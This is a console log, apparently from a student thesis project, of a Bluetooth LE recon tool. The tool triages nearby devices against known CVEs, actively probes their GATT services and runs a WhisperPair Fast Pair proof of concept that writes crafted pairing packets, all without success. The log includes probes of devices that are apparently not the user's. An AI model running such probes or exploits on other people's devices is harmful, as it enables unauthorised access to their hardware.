D:\GoCrazy\Licenta\Lectura\alpha01>dotnet run -- --no-scan --connect --debug
[CONECTAT] Da, exista 1 dispozitiv(e) conectat(e) la laptop:
 - [BR/EDR] Philips TAT3509 (Bluetooth#Bluetooth38:d5:7a:be:fc:58-18:9c:2c:e2:ad:64)
[LOOKUP] Bluetooth SIG incarcat: 4071 companii.
[LOOKUP] OUI incarcat: 40765 prefixe.
[DB] Istoric incarcat: 16 dispozitive.
[DB] Salvat in D:\GoCrazy\Licenta\Lectura\alpha01\bin\Debug\net10.0-windows10.0.19041.0\devices_db.json
[PASIV] Finalizat in 89 ms | observate: 0, persistate: 0, rotative ignorate: 0.
[REZULTAT] Dispozitive din istoric (--no-scan): 16 (afisate/analizate: 16)
[RECON] Reguli incarcate: 9 din vulnerabilities.json

=================================================================
 REZULTAT TRIAJ PASIV (RECON): 2 candidati din 16 dispozitive
=================================================================
[TARGET] (fara nume) (F7C02CE2AD64) | BLE (advertising pasiv) | RSSI: -44 dBm
   -> [Candidat] WhisperPair (Google Fast Pair Pairing-State Bypass) (CVE-2025-36911)
      Semnale: Service UUID: 0000fe2c-0000-1000-8000-00805f9b34fb; Service UUID: FastPair_ModelID:0x0A4000; Google Fast Pair Model ID detectat: FastPair_ModelID:0x0A4000
      Pas activ: Sondă activă GATT: Tentativă de citire a caracteristicilor din serviciul 0xFE2C fără ca dispozitivul să fie în mod de pairing. Succesul indică lipsa validării stării.
[TARGET] HwZ_fb013d24fe002b1b1c (00A050FC16DC) | BLE (advertising pasiv) | RSSI: -98 dBm
   -> [NeevaluabilFaraTestActiv] Cypress PSoC4 BLE Stack 3.66 Vulnerability (CVE-2025-44557)
      Semnale: Vendor/Chipset keyword: Cypress; Vendor/Chipset keyword: Infineon
      Pas activ: Confirmare stiva BLE 3.66 si test activ de pairing SMP.
   -> [NeevaluabilFaraTestActiv] SweynTooth BLE Link Layer & SMP Crashes / Bypass (CVE-2019-16336 / SweynTooth)
      Semnale: Vendor/Chipset keyword: Cypress
      Pas activ: Test activ LL/SMP malformat cu nRF52840 dongle (SweynTooth test suite) pe dispozitive BLE 4.0 - 5.0.
=================================================================
[RECON] Candidati salvati in: D:\GoCrazy\Licenta\Lectura\alpha01\bin\Debug\net10.0-windows10.0.19041.0\recon_targets.json

D:\GoCrazy\Licenta\Lectura\alpha01>dotnet run -- --help
Utilizare:
  dotnet run -- [optiuni]

Optiuni disponibile:
  --help, -h               Afiseaza acest mesaj de ajutor si iese.
  --scan=<secunde>         Durata scanarii pasive BLE (implicit: 8 secunde).
  --no-scan                Sare peste scanarea BLE (analizeaza doar istoricul din devices_db.json).
  --connect[=<filtru>]     Ruleaza triajul pasiv (ReconEngine) si salveaza candidatii in recon_targets.json.
  --active-scan            Ruleaza sondarea activa GATT (enumera serviciile, citeste 0x180A si testeaza 0xFE2C) pe tintele conectabile.
  --whisper-poc[=<MAC>]    PoC WhisperPair (CVE-2025-36911): scrie Key-based Pairing si citeste raspunsul. DOAR pe dispozitive proprii; necesita filtru MAC.
  --whisper-selftest       Ruleaza testele deterministe (builder/parser/AES) fara hardware Bluetooth.
  --debug                  Afiseaza detalii suplimentare in timpul scanarii si filtrarii.

Optiuni rezervate (parsate, dar inca nefolosite):
  --fast, --no-prompt, --timeout=<sec>, --enum-timeout=<sec>

Exemple:
  dotnet run -- --help
  dotnet run -- --scan=10 --debug
  dotnet run -- --no-scan --connect=2CE2AD64
  dotnet run -- --scan=6 --connect=2CE2AD64 --active-scan
  dotnet run -- --no-scan --connect=D1D32CE2AD64 --active-scan
  dotnet run -- --whisper-selftest
  dotnet run -- --scan=10 --whisper-poc=C4022CE2AD64

D:\GoCrazy\Licenta\Lectura\alpha01>dotnet run -- --no-scan --connect --active-scan --debug
[CONECTAT] Da, exista 1 dispozitiv(e) conectat(e) la laptop:
 - [BR/EDR] Philips TAT3509 (Bluetooth#Bluetooth38:d5:7a:be:fc:58-18:9c:2c:e2:ad:64)
[LOOKUP] Bluetooth SIG incarcat: 4071 companii.
[LOOKUP] OUI incarcat: 40765 prefixe.
[DB] Istoric incarcat: 16 dispozitive.
[DB] Salvat in D:\GoCrazy\Licenta\Lectura\alpha01\bin\Debug\net10.0-windows10.0.19041.0\devices_db.json
[PASIV] Finalizat in 92 ms | observate: 0, persistate: 0, rotative ignorate: 0.
[REZULTAT] Dispozitive din istoric (--no-scan): 16 (afisate/analizate: 16)
[RECON] Reguli incarcate: 9 din vulnerabilities.json

=================================================================
 REZULTAT TRIAJ PASIV (RECON): 2 candidati din 16 dispozitive
=================================================================
[TARGET] (fara nume) (F7C02CE2AD64) | BLE (advertising pasiv) | RSSI: -44 dBm
   -> [Candidat] WhisperPair (Google Fast Pair Pairing-State Bypass) (CVE-2025-36911)
      Semnale: Service UUID: 0000fe2c-0000-1000-8000-00805f9b34fb; Service UUID: FastPair_ModelID:0x0A4000; Google Fast Pair Model ID detectat: FastPair_ModelID:0x0A4000
      Pas activ: Sondă activă GATT: Tentativă de citire a caracteristicilor din serviciul 0xFE2C fără ca dispozitivul să fie în mod de pairing. Succesul indică lipsa validării stării.
[TARGET] HwZ_fb013d24fe002b1b1c (00A050FC16DC) | BLE (advertising pasiv) | RSSI: -98 dBm
   -> [NeevaluabilFaraTestActiv] Cypress PSoC4 BLE Stack 3.66 Vulnerability (CVE-2025-44557)
      Semnale: Vendor/Chipset keyword: Cypress; Vendor/Chipset keyword: Infineon
      Pas activ: Confirmare stiva BLE 3.66 si test activ de pairing SMP.
   -> [NeevaluabilFaraTestActiv] SweynTooth BLE Link Layer & SMP Crashes / Bypass (CVE-2019-16336 / SweynTooth)
      Semnale: Vendor/Chipset keyword: Cypress
      Pas activ: Test activ LL/SMP malformat cu nRF52840 dongle (SweynTooth test suite) pe dispozitive BLE 4.0 - 5.0.
=================================================================
[RECON] Candidati salvati in: D:\GoCrazy\Licenta\Lectura\alpha01\bin\Debug\net10.0-windows10.0.19041.0\recon_targets.json

[ACTIVE] Pornire sondare GATT...
[INFO] ================================================
[INFO] PENTRU REZULTATE CORECTE, ASIGURĂ-TE CĂ:
[INFO]   1. Ținta BLE NU este conectată la laptop
[INFO]   2. Ținta BLE NU este conectată la alt dispozitiv (telefon)
[INFO]   3. Ținta este în mod discoverable/pairing (dacă e necesar)
[INFO]   4. Ținta este în raza de acoperire (RSSI > -70 dBm ideal)
[INFO] ================================================


[ACTIVE] Sondare 189C2C39063D ((fara nume))...
  Transport: BLE (advertising pasiv)
  RSSI: -42 dBm | AddressKind: Public
  -> Tentativa conectare la 189C2C39063D ((fara nume))...
  -> Tip adresă: Public, Timeout: 15s, Retry: 3
  -> Încercarea 1/3...
  -> Conectare reușită la încercarea 1.
  -> Încercare enumerare servicii 1/3...
  -> Status conexiune: Connected
  -> Enumerare servicii reușită la încercarea 1.
  -> Serviciu GATT: 00001800-0000-1000-8000-00805f9b34fb
  -> Nume GATT (0x2A00): Philips TAT3509
  -> Serviciu GATT: 0000ae00-0000-1000-8000-00805f9b34fb
  -> Serviciu GATT: 80727376-7380-8372-6965-688072797869

[ACTIVE] Sondare F7C02CE2AD64 ((fara nume))...
  Transport: BLE (advertising pasiv)
  RSSI: -44 dBm | AddressKind: Random-Static
  -> Tentativa conectare la F7C02CE2AD64 ((fara nume))...
  -> Tip adresă: Random-Static, Timeout: 15s, Retry: 3
  -> Încercarea 1/3...
  -> Conectare reușită la încercarea 1.
  -> Încercare enumerare servicii 1/3...
  -> Status conexiune: Connected
  -> Enumerare servicii reușită la încercarea 1.
  -> Serviciu GATT: 00001800-0000-1000-8000-00805f9b34fb
  -> Nume GATT (0x2A00): Philips TAT3509(BLE)
  -> Serviciu GATT: 0000fe2c-0000-1000-8000-00805f9b34fb
  -> [!] Serviciu Google Fast Pair (0xFE2C) detectat. Se testează accesul neautentificat...
  -> [!] SUCCES: Citire neautentificată pe caracteristica fe2c1233-8366-4814-8eb0-01de32100bea

[ACTIVE] Sondare A457A0DA601D ((fara nume))...
  Transport: BLE (advertising pasiv)
  RSSI: -88 dBm | AddressKind: Public
  -> Tentativa conectare la A457A0DA601D ((fara nume))...
  -> Tip adresă: Public, Timeout: 15s, Retry: 3
  -> Încercarea 1/3...
  -> Conectare reușită la încercarea 1.
  -> Încercare enumerare servicii 1/3...
  -> Status conexiune: Disconnected
  -> Status conexiune: Disconnected
  -> Enumerare servicii eșuată: Unreachable
  -> Încercare enumerare servicii 2/3...
  -> Enumerare servicii eșuată: Unreachable
  -> Încercare enumerare servicii 3/3...
  -> Enumerare servicii eșuată: Unreachable
  -> Acces GATT esuat: Unreachable

[ACTIVE] Sondare 00A050FC16DC (HwZ_fb013d24fe002b1b1c)...
  Transport: BLE (advertising pasiv)
  RSSI: -98 dBm | AddressKind: Public
  -> Tentativa conectare la 00A050FC16DC (HwZ_fb013d24fe002b1b1c)...
  -> Tip adresă: Public, Timeout: 15s, Retry: 3
  -> Încercarea 1/3...
  -> Conectare reușită la încercarea 1.
  -> Încercare enumerare servicii 1/3...
  -> Enumerare servicii eșuată: Unreachable
^C
D:\GoCrazy\Licenta\Lectura\alpha01>dotnet run -- --help
Utilizare:
  dotnet run -- [optiuni]

Optiuni disponibile:
  --help, -h               Afiseaza acest mesaj de ajutor si iese.
  --scan=<secunde>         Durata scanarii pasive BLE (implicit: 8 secunde).
  --no-scan                Sare peste scanarea BLE (analizeaza doar istoricul din devices_db.json).
  --connect[=<filtru>]     Ruleaza triajul pasiv (ReconEngine) si salveaza candidatii in recon_targets.json.
  --active-scan            Ruleaza sondarea activa GATT (enumera serviciile, citeste 0x180A si testeaza 0xFE2C) pe tintele conectabile.
  --whisper-poc[=<MAC>]    PoC WhisperPair (CVE-2025-36911): scrie Key-based Pairing si citeste raspunsul. DOAR pe dispozitive proprii; necesita filtru MAC.
  --whisper-selftest       Ruleaza testele deterministe (builder/parser/AES) fara hardware Bluetooth.
  --debug                  Afiseaza detalii suplimentare in timpul scanarii si filtrarii.

Optiuni rezervate (parsate, dar inca nefolosite):
  --fast, --no-prompt, --timeout=<sec>, --enum-timeout=<sec>

Exemple:
  dotnet run -- --help
  dotnet run -- --scan=10 --debug
  dotnet run -- --no-scan --connect=2CE2AD64
  dotnet run -- --scan=6 --connect=2CE2AD64 --active-scan
  dotnet run -- --no-scan --connect=D1D32CE2AD64 --active-scan
  dotnet run -- --whisper-selftest
  dotnet run -- --scan=10 --whisper-poc=C4022CE2AD64

D:\GoCrazy\Licenta\Lectura\alpha01>dotnet run -- --whisper-poc=F7C02CE2AD64
[CONECTAT] Da, exista 1 dispozitiv(e) conectat(e) la laptop:
 - [BR/EDR] Philips TAT3509 (Bluetooth#Bluetooth38:d5:7a:be:fc:58-18:9c:2c:e2:ad:64)
[LOOKUP] Bluetooth SIG incarcat: 4071 companii.
[LOOKUP] OUI incarcat: 40765 prefixe.
[DB] Istoric incarcat: 16 dispozitive.
[INFO] Scanare pasivă BLE (WinRT). BR/EDR Inquiry nu este suportat nativ.
[DB] Salvat in D:\GoCrazy\Licenta\Lectura\alpha01\bin\Debug\net10.0-windows10.0.19041.0\devices_db.json
[PASIV] Finalizat in 8125 ms | observate: 17, persistate: 12, rotative ignorate: 5.
[REZULTAT] Dispozitive in sesiune: 12 (afisate/analizate: 1)
[RECON] Reguli incarcate: 9 din vulnerabilities.json

=================================================================
 REZULTAT TRIAJ PASIV (RECON): 1 candidati din 1 dispozitive
=================================================================
[TARGET] (fara nume) (F7C02CE2AD64) | BLE (advertising pasiv) | RSSI: -44 dBm
   -> [Candidat] WhisperPair (Google Fast Pair Pairing-State Bypass) (CVE-2025-36911)
      Semnale: Service UUID: 0000fe2c-0000-1000-8000-00805f9b34fb; Service UUID: FastPair_ModelID:0x0A4000; Google Fast Pair Model ID detectat: FastPair_ModelID:0x0A4000
      Pas activ: Sondă activă GATT: Tentativă de citire a caracteristicilor din serviciul 0xFE2C fără ca dispozitivul să fie în mod de pairing. Succesul indică lipsa validării stării.
=================================================================
[RECON] Candidati salvati in: D:\GoCrazy\Licenta\Lectura\alpha01\bin\Debug\net10.0-windows10.0.19041.0\recon_targets.json

[WHISPER-POC] Test Key-based Pairing (CVE-2025-36911).
[WHISPER-POC] DOAR pe dispozitive proprii. Nu se face pairing BR/EDR, nu se scrie Account Key.

[WHISPER-POC] Țintă: F7C02CE2AD64 ((fara nume))
  Connectable(advertising): True - se încearcă oricum, conform paperului.
  -> [WHISPER-POC] Conectare BLE la F7C02CE2AD64 (Random)...
  -> [WHISPER-POC] RawKbp: scriere 0011F7C02CE2AD64A2A8AF302028F6BA
  -> [WHISPER-POC] Retroactive: scriere 000AF7C02CE2AD640000000000009A7D
  -> [WHISPER-POC] Extended: scriere 0010F7C02CE2AD64DCA45328D5CBEA82
  -> [WHISPER-POC] RawWithSeeker: scriere 0011F7C02CE2AD64000000000000F048
  -> [WHISPER-POC] conectare 1/3: OK
  -> [WHISPER-POC] RawKbp: scriere acceptată
  -> [WHISPER-POC] RawKbp: fără răspuns în 5s
  -> [WHISPER-POC] Retroactive: scriere acceptată
  -> [WHISPER-POC] Retroactive: fără răspuns în 5s
  -> [WHISPER-POC] Extended: scriere acceptată
  -> [WHISPER-POC] Extended: fără răspuns în 5s
  -> [WHISPER-POC] RawWithSeeker: scriere acceptată
  -> [WHISPER-POC] RawWithSeeker: fără răspuns în 5s
[DB] Salvat in D:\GoCrazy\Licenta\Lectura\alpha01\bin\Debug\net10.0-windows10.0.19041.0\devices_db.json

[WHISPER-POC] Finalizat: 0/1 răspunsuri pozitive.

D:\GoCrazy\Licenta\Lectura\alpha01>dotnet run -- --whisper-poc=2CE2AD64
[CONECTAT] Da, exista 1 dispozitiv(e) conectat(e) la laptop:
 - [BR/EDR] Philips TAT3509 (Bluetooth#Bluetooth38:d5:7a:be:fc:58-18:9c:2c:e2:ad:64)
[LOOKUP] Bluetooth SIG incarcat: 4071 companii.
[LOOKUP] OUI incarcat: 40765 prefixe.
[DB] Istoric incarcat: 19 dispozitive.
[INFO] Scanare pasivă BLE (WinRT). BR/EDR Inquiry nu este suportat nativ.
[DB] Salvat in D:\GoCrazy\Licenta\Lectura\alpha01\bin\Debug\net10.0-windows10.0.19041.0\devices_db.json
[PASIV] Finalizat in 8139 ms | observate: 11, persistate: 9, rotative ignorate: 2.
[REZULTAT] Dispozitive in sesiune: 9 (afisate/analizate: 1)
[RECON] Reguli incarcate: 9 din vulnerabilities.json

=================================================================
 REZULTAT TRIAJ PASIV (RECON): 1 candidati din 1 dispozitive
=================================================================
[TARGET] (fara nume) (F7C02CE2AD64) | BLE (advertising pasiv) | RSSI: -45 dBm
   -> [Candidat] WhisperPair (Google Fast Pair Pairing-State Bypass) (CVE-2025-36911)
      Semnale: Service UUID: 0000fe2c-0000-1000-8000-00805f9b34fb; Service UUID: FastPair_ModelID:0x0A4000; Google Fast Pair Model ID detectat: FastPair_ModelID:0x0A4000
      Pas activ: Sondă activă GATT: Tentativă de citire a caracteristicilor din serviciul 0xFE2C fără ca dispozitivul să fie în mod de pairing. Succesul indică lipsa validării stării.
=================================================================
[RECON] Candidati salvati in: D:\GoCrazy\Licenta\Lectura\alpha01\bin\Debug\net10.0-windows10.0.19041.0\recon_targets.json

[WHISPER-POC] Test Key-based Pairing (CVE-2025-36911).
[WHISPER-POC] DOAR pe dispozitive proprii. Nu se face pairing BR/EDR, nu se scrie Account Key.

[WHISPER-POC] Țintă: F7C02CE2AD64 ((fara nume))
  Connectable(advertising): True - se încearcă oricum, conform paperului.
  -> [WHISPER-POC] Conectare BLE la F7C02CE2AD64 (Random)...
  -> [WHISPER-POC] RawKbp: scriere 0011F7C02CE2AD647147FD28D3EEB11F
  -> [WHISPER-POC] Retroactive: scriere 000AF7C02CE2AD64000000000000701A
  -> [WHISPER-POC] Extended: scriere 0010F7C02CE2AD646B9B4BCCF42B2578
  -> [WHISPER-POC] RawWithSeeker: scriere 0011F7C02CE2AD64000000000000FF4C
  -> [WHISPER-POC] conectare 1/3: OK
  -> [WHISPER-POC] RawKbp: scriere acceptată
  -> [WHISPER-POC] RawKbp: fără răspuns în 5s
  -> [WHISPER-POC] Retroactive: scriere acceptată
  -> [WHISPER-POC] Retroactive: fără răspuns în 5s
  -> [WHISPER-POC] Extended: scriere acceptată
  -> [WHISPER-POC] Extended: fără răspuns în 5s
  -> [WHISPER-POC] RawWithSeeker: scriere acceptată
  -> [WHISPER-POC] RawWithSeeker: fără răspuns în 5s
[DB] Salvat in D:\GoCrazy\Licenta\Lectura\alpha01\bin\Debug\net10.0-windows10.0.19041.0\devices_db.json

[WHISPER-POC] Finalizat: 0/1 răspunsuri pozitive.

D:\GoCrazy\Licenta\Lectura\alpha01>dotnet run -- --whisper-selftest
[WHISPER-POC] Teste deterministe (fără hardware Bluetooth):
  OK   RAW.request.length
  OK   RAW.type
  OK   RAW.flags
  OK   RAW.address
  OK   RAW.salt.is.nonzero
  OK   RAW.secret.padding
  OK   RETRO.flags
  OK   RETRO.seeker
  OK   RETRO.secret.length
  OK   EXT.flags
  OK   NOFLAGS.flags
  OK   NOFLAGS.address
  OK   BONDONLY.flags
  OK   BONDONLY.salt
  OK   parse.standard
  OK   parse.extended
  OK   parse.encrypted
  OK   aes.nist.vector
  OK   aes.roundtrip
  OK   crypto.session.key
[WHISPER-POC] 20/20 teste trecute.

D:\GoCrazy\Licenta\Lectura\alpha01>dotnet run -- --scan=10 --whisper-poc=2CE2AD64
[CONECTAT] Nu exista niciun dispozitiv Bluetooth conectat la laptop in acest moment.
[LOOKUP] Bluetooth SIG incarcat: 4071 companii.
[LOOKUP] OUI incarcat: 40765 prefixe.
[DB] Istoric incarcat: 28 dispozitive.
[INFO] Scanare pasivă BLE (WinRT). BR/EDR Inquiry nu este suportat nativ.
[DB] Salvat in D:\GoCrazy\Licenta\Lectura\alpha01\bin\Debug\net10.0-windows10.0.19041.0\devices_db.json
[PASIV] Finalizat in 10134 ms | observate: 13, persistate: 10, rotative ignorate: 3.
[REZULTAT] Dispozitive in sesiune: 10 (afisate/analizate: 1)
[RECON] Reguli incarcate: 9 din vulnerabilities.json

=================================================================
 REZULTAT TRIAJ PASIV (RECON): 1 candidati din 1 dispozitive
=================================================================
[TARGET] (fara nume) (E38A2CE2AD64) | BLE (advertising pasiv) | RSSI: -56 dBm
   -> [Candidat] WhisperPair (Google Fast Pair Pairing-State Bypass) (CVE-2025-36911)
      Semnale: Service UUID: 0000fe2c-0000-1000-8000-00805f9b34fb; Service UUID: FastPair_ModelID:0x23C1A9; Google Fast Pair Model ID detectat: FastPair_ModelID:0x23C1A9
      Pas activ: Sondă activă GATT: Tentativă de citire a caracteristicilor din serviciul 0xFE2C fără ca dispozitivul să fie în mod de pairing. Succesul indică lipsa validării stării.
=================================================================
[RECON] Candidati salvati in: D:\GoCrazy\Licenta\Lectura\alpha01\bin\Debug\net10.0-windows10.0.19041.0\recon_targets.json

[WHISPER-POC] Test Key-based Pairing (CVE-2025-36911).
[WHISPER-POC] DOAR pe dispozitive proprii. Nu se face pairing BR/EDR, nu se scrie Account Key.

[WHISPER-POC] Țintă: E38A2CE2AD64 ((fara nume))
  Connectable(advertising): True - se încearcă oricum, conform paperului.
  -> [WHISPER-POC] Conectare BLE la E38A2CE2AD64 (Random)...
  -> [WHISPER-POC] Caracteristici 0xFE2C (diagnostic):
     fe2c1233-8366-4814-8eb0-01de32100bea | Read
     fe2c1234-8366-4814-8eb0-01de32100bea | Write, Notify
     fe2c1235-8366-4814-8eb0-01de32100bea | Write, Notify
     fe2c1236-8366-4814-8eb0-01de32100bea | Write
     fe2c1237-8366-4814-8eb0-01de32100bea | Write, Notify
     00002a26-0000-1000-8000-00805f9b34fb | Read
  -> [WHISPER-POC] CCCD fe2c1234-8366-4814-8eb0-01de32100bea -> Notify: Success
  -> [WHISPER-POC] CCCD fe2c1235-8366-4814-8eb0-01de32100bea -> Notify: Success
  -> [WHISPER-POC] CCCD fe2c1237-8366-4814-8eb0-01de32100bea -> Notify: Success
  -> [WHISPER-POC] RawKbp: scriere 0011E38A2CE2AD648E4348CBFB7CDA6B
  -> [WHISPER-POC] Retroactive: scriere 000AE38A2CE2AD64000000000000E5B0
  -> [WHISPER-POC] Extended: scriere 0010E38A2CE2AD645F4FD1DE1FD44780
  -> [WHISPER-POC] NoFlags: scriere 0000E38A2CE2AD64893FB327088ADB1B
  -> [WHISPER-POC] InitiateBondingOnly: scriere 0001E38A2CE2AD64296DF88FF8C14727
  -> [WHISPER-POC] RawWithSeeker: scriere 0011E38A2CE2AD640000000000006D85
  -> [WHISPER-POC] conectare 1/3: OK
  -> [WHISPER-POC] RawKbp: scriere acceptată
  -> [WHISPER-POC] RawKbp: fără răspuns în 12s
  -> [WHISPER-POC] Retroactive: scriere acceptată
  -> [WHISPER-POC] Retroactive: fără răspuns în 12s
  -> [WHISPER-POC] Extended: scriere acceptată
  -> [WHISPER-POC] Extended: fără răspuns în 12s
  -> [WHISPER-POC] NoFlags: scriere acceptată
  -> [WHISPER-POC] NoFlags: fără răspuns în 12s
  -> [WHISPER-POC] InitiateBondingOnly: scriere acceptată
  -> [WHISPER-POC] InitiateBondingOnly: fără răspuns în 12s
  -> [WHISPER-POC] RawWithSeeker: scriere acceptată
  -> [WHISPER-POC] RawWithSeeker: fără răspuns în 12s
[DB] Salvat in D:\GoCrazy\Licenta\Lectura\alpha01\bin\Debug\net10.0-windows10.0.19041.0\devices_db.json

[WHISPER-POC] Finalizat: 0/1 răspunsuri pozitive.

[RECON] Triaj după PoC WhisperPair...
[RECON] Reguli incarcate: 9 din vulnerabilities.json

=================================================================
 REZULTAT TRIAJ PASIV (RECON): 1 candidati din 1 dispozitive
=================================================================
[TARGET] (fara nume) (E38A2CE2AD64) | BLE (advertising pasiv) | RSSI: -56 dBm
   -> [Candidat] WhisperPair (Google Fast Pair Pairing-State Bypass) (CVE-2025-36911)
      Semnale: Service UUID: 0000fe2c-0000-1000-8000-00805f9b34fb; Service UUID: FastPair_ModelID:0x23C1A9; Google Fast Pair Model ID detectat: FastPair_ModelID:0x23C1A9
      Pas activ: Sondă activă GATT: Tentativă de citire a caracteristicilor din serviciul 0xFE2C fără ca dispozitivul să fie în mod de pairing. Succesul indică lipsa validării stării.
=================================================================
[RECON] Candidati actualizati salvati in: D:\GoCrazy\Licenta\Lectura\alpha01\bin\Debug\net10.0-windows10.0.19041.0\recon_targets.json

```